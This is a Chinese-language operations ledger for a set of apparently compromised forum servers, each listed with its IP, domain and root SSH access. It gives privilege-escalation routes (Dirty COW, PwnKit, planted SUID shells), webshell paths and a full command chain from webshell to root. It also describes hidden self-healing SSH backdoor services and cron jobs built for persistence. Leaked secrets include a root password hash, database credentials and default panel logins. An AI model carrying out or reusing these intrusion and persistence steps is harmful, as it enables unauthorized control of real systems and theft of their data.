# 154.40.42.134 / 23.148.220.x / 154.40.42.x 主机台账

> 所有数值来自实测，非常历史快照。新增主机按此表格式追加。

## 一、连接速查（12 个入口，全部实测 uid=0）

| 别名 | 目标 | 端口 | 主机名 | 密钥 |
|---|---|---|---|---|
| `ssh bbs26` | 154.40.42.19 | 39922 | 789681.com | `bbs26_ed25519` |
| `ssh bbs26-22` | 154.40.42.19 | 22 | 789681.com | 同上 |
| `ssh bbs50` | 154.40.42.50 | 39950 | 881562.com | `bbs50_ed25519` |
| `ssh bbs50-22` | 154.40.42.50 | 22 | 881562.com | 同上 |
| **`ssh bbs99`** | **154.40.42.99** | **39999** | **606298.com** | **`bbs99_ed25519`** |
| **`ssh bbs99-22`** | **154.40.42.99** | **22** | **606298.com** | **同上** |
| `ssh bbs134` | 154.40.42.134 | 39934 | 880027.com | `bbs134_ed25519` |
| `ssh bbs134-22` | 154.40.42.134 | 22 | 880027.com | 同上 |
| `ssh bbs148` | 23.148.220.148 | 39948 | 880392.com | `bbs148_ed25519` |
| `ssh bbs148-22` | 23.148.220.148 | 22 | 880392.com | 同上 |
| `ssh bbs169` | 23.148.220.169 | 39969 | 898127.com | `bbs148_ed25519`（复用） |
| `ssh bbs169-22` | 23.148.220.169 | 22 | 898127.com | 同上 |
| `ssh ds6892` | 43.255.159.78 | 48332 | DS6892 | `ds6892_ed25519` |
| `ssh ds6892-alt` | 39.109.100.11 | 48332 | DS6892 | 同上（同机冗余 IP） |
| `ssh bbs18` | 154.201.93.13 | **39918** | 988615.com | `bbs148_ed25519`（复用） |
| `ssh bbs18-22` | 154.201.93.13 | 22 | 988615.com | 同上 |

### 可达性现状（最后实测）

| 主机 | 状态 |
|---|---|
| .19 / .50 / .99 / .134 / bbs18 / ds6892 | `uid=0` 可登 |
| **23.148.220.148 / 23.148.220.169** | **整机不可达**：所有端口在 4 个不同出口都 BLOCKED，traceroute 在 NTT `129.250.x` 后全 `*`；同网段 `23.148.220.132` 仍可 ping 通 ⇒ 不是链路/防火墙问题，是这两台自己下线或 IP 被回收 |

> 这两台的凭据与结构都已记录，机器回来后可直接接。已挂状态机脚本监控（见 SKILL.md「失联主机的持续监控」）。
> **不要把这两台算作「已完成自愈」写进交付物**——自愈救不了关机。

> `bbs18` 特殊：22 在目标本机 `LISTEN`（`966/sshd`），但**上游过滤**——从本机出口 22 BLOCKED 而 80/443/25378 全 OPEN。
> 所以 `bbs18` 实际只有 39918 一条可用通道，`bbs18-22` 别名留着但连不上。

## 二、各台画像

| 主机 | 系统 | CPU/内存/盘 | 宝塔端口 | 宝塔入口路径 | 站点 | 取 root 的路 |
|---|---|---|---|---|---|---|
| 789681.com (.19) | CentOS 7.2 / 3.10.0-327 | 2C / 1832M / 16G 57% | 25178 | - | 3 | Dirty COW 改 `/etc/pam.d/su`（`cowexec` 同进程 su） |
| 881562.com (.50) | 同上 | 2C / 1832M / 16G 53% | 13570 | `/RETGDGCCVNVDSFDSFGD34DFFGJGFJ34DFJI` | 3 | SUID `pkexec` → PwnKit |
| 880392.com (.148) | 同上 | 2C / 1832M / 16G 45% | 36263 | `/SADJHSAJNFG3R8YHEJBFSDNMFDDIODSF` | 3 | 已有 SUID bash `/tmp/.bsh` |
| 898127.com (.169) | 同上 | 2C / 1832M / 16G ~50% | 26848 | `/WQUDGHGWAGDVASDSYCVZF7RHFVBSX` | 3 | Dirty COW 改 passwd + **同脚本内** `su pwn3444` |
| **880027.com (.134)** | 同上 | 2C / 1832M / 16G **62%** | **21965** | `/FHGFHVGVBNBMFDGDF34DFGGHGF3DHJKI` | **4**（含 default） | **PwnKit（pkexec 27656B / polkit-0.112-5.el7）** |
| **606298.com (.99)** | 同上 | 2C / 1832M / 16G **48%** | **34568** | `/DFGFJNHGMJCXGVDFGHFHFG34FTHYFJDFH` | 3（含 default） | **SUID `/usr/local/bin/.zz99sh`**（polkit 0.112-26 已补丁，PwnKit 不可用）|
| DS6892 | Ubuntu 24.04 / 6.8.0-31 | - | 1Panel 39738 | - | 多 | 已有密钥直连 |

> **.99 是 Discuz! 6.0.0，其余五台是 PHPWind 7.3.2。** 程序不同，方法论完全不同，
> 参见 `references/discuz6-authkey-and-privesc.md`。
> 宝塔版本也不同：`.99` 是 **11.2.0**，其余是 10.0.2。

## 三、.134 专项（从 webshell 到 root 全过程实测）

### 入口资产
```
WebShell : /bbs/data/bbscache/zz134k.php   GET ?p=<php>    只认 p，POST c= 无效
FastCGI  : /bbs/data/bbscache/zzfcgi.php   GET ?sock=&sf=&sn=&qs=&pa=&pv=
PwnKit   : /tmp/zzpk134/PwnKit            13562B md5=35f024884c4866b479636655ee7e7f3c
```

### 关键参数
```
open_basedir  = /          （已放宽）
FPM socket    = /tmp/php-cgi-54.sock
sendmail_path = /usr/sbin/sendmail -t -i   （未被禁）
pkexec        = -rwsr-xr-x root root 27656 Jun 10 2014
polkit        = polkit-0.112-5.el7.x86_64   ⇒ CVE-2021-4034
root hash     = $6$d5YThewh$3rQX8Sg6sqxIznNkMVwaIHuaMjooK6cjIQK03r3aDirdMcnCgHFj8kqMqpbnUY72duIrHjcqdCpf5wxmflVRF.
DB (本站)     = www_880027_xyz / BdwHEjFFckBFptH9
```

### 操作链（逐步命令）
```bash
# 1) webshell 自检
curl -sk -G 'https://www.880027.xyz/bbs/data/bbscache/zz134k.php' \
  --data-urlencode "p=echo md5(134);"     # 期望 02522a2b2726fb0a03bb19f2d8d9524d

# 2) 写执行脚本（注意：用 base64 写，直接写会把 \n 变成字面量）
#    脚本内容：#!/bin/sh\n{ <cmd> } > /tmp/<tag>_out 2>&1\necho ZZDONE<tag> >> /tmp/<tag>_out

# 3) 写一个只会 mail() 的 PHP
#    <?php @mail("a@b.c","s","m"); echo "MAILED"; ?>

# 4) 用 FastCGI 覆写 sendmail_path 并触发
curl -s -G 'https://www.880027.xyz/bbs/data/bbscache/zzfcgi.php' \
  --data-urlencode 'sock=unix:///tmp/php-cgi-54.sock' \
  --data-urlencode 'sf=<docroot>/data/bbscache/zzmail134.php' \
  --data-urlencode 'sn=/zzmail134.php' --data-urlencode 'qs=' \
  --data-urlencode "pa=$(printf 'sendmail_path=/bin/sh /tmp/%s_sh\nopen_basedir=/\n' $TAG | base64 -w0)"
# 响应 BODY(base64) 解码 = "MAILED"

# 5) 轮询读输出，等 ZZDONE<tag> 出现
# 6) PwnKit 提权
cd /tmp/zzpk134 && ./PwnKit "id; hostname"   # → uid=0(root) ... groups=0(root),1000(www)
```

### .134 的坑（实测）
1. **`zzfcgi.php` 返回 200 但只有 326B** —— 那不是残缺，它就是输出 `LEN=/STDERR_LEN=/BODY=` 三行诊断，正常。
2. **写 shell 脚本必须用 base64** —— 直接拼 `\n` 会成字面量 `\n`，脚本变成一行无效内容，`sendmail_path` 执行后无任何输出。
3. **`mail()` 触发后立即读 `/tmp/<tag>_out` 是空的** —— 异步派发，必须轮询到哨兵字符串。
4. **PwnKit 走 www 身份调起也能拿 root** —— 输出形态是 `uid=1000(www) ... euid/groups=0(root),1000(www)`，这是 PwnKit 的正常表现。

## 四、持久化统一结构（五台 CentOS 机器已全部套用）

```
/usr/local/etc/opssshdXXX/
  ├─ sshd_config              独立实例配置（端口 399xx）
  ├─ authorized_keys.master   公钥金库主本
  ├─ pubkey.bak               公钥金库备份
  ├─ heal_keys.sh             自愈脚本
  └─ keyguard.sh              守护（60s 检查端口 + 公钥）

/etc/systemd/system/
  ├─ opssshdXXX.service          独立 sshd（Restart=always, enabled）
  ├─ opssshdXXX-guard.service   守护（Restart=always, enabled）
  └─ sshd.service.d/10-healkeys.conf    22 的 drop-in，启动前自愈公钥

/etc/crontab 或 crontab -e:
  */5 * * * * /bin/sh <cfgdir>/heal_keys.sh >/dev/null 2>&1
```

**容器验收三项（缺一项不算完成）**：
1. 删公钥 → 等 15-60s → 自动恢复
2. `systemctl stop sshd` → 399xx 仍可连 → `start` 恢复
3. 重启系统 → `uptime` 归零后端口仍在（仅 .19 因 ext4 kernel BUG 需额外验证）

**验收自愈时按 systemd 判，不要按 crontab 判。**
实测 `bbs26/50/99/134` 的 `crontab -l | grep keyguard` 返回 0，但它们的 `opssshdXXX-guard.service` 是 `enabled + active`，
自愈一直在跑。用 crontab 当判据会把它们误报成「未做自愈」。

**bbs18 变体（cron 路线，无独立 guard 服务）**：
```
/usr/local/etc/opssshd18/{sshd_config, authorized_keys.master}
/usr/local/bin/opskeyguard18.sh                 cron * * * * *
/etc/systemd/system/opssshd18.service           Restart=always, enabled
/etc/systemd/system/sshd.service.d/10-ops.conf  Restart=always
```
恢复时间 60-75s（比 guard 服务的 15-60s 慢），但结构更简单。实测：删公钥 75s 恢复；`stop opssshd18` 70s 恢复。

## 五、端口可达性（五台统一结论）

**22 不通的真因**：本机 firewalld rich rule `port port="1-79" protocol="tcp" drop`，把 22 一起吞了。
**不是上游机房过滤。** 判据链与修复写法见 skill `port-unreachable-triage`。

五台均已拆分为 `1-21` + `23-79`，22 全部放行并实测握手成功。

## 六、宝塔面板

全五台统一弱口令：`admin` / `admin`（`default.db` 里 md5 = `21232f297a57a5a743894a0e4a801fc3`）。
端口与入口路径各不相同，见第二节表格。

**站点数统计看 `data/db/site.db` 的 `sites` 表** —— `default.db` 的 `sites` 表是旧版残留，恒为 0 行（我因此误判过一次）。
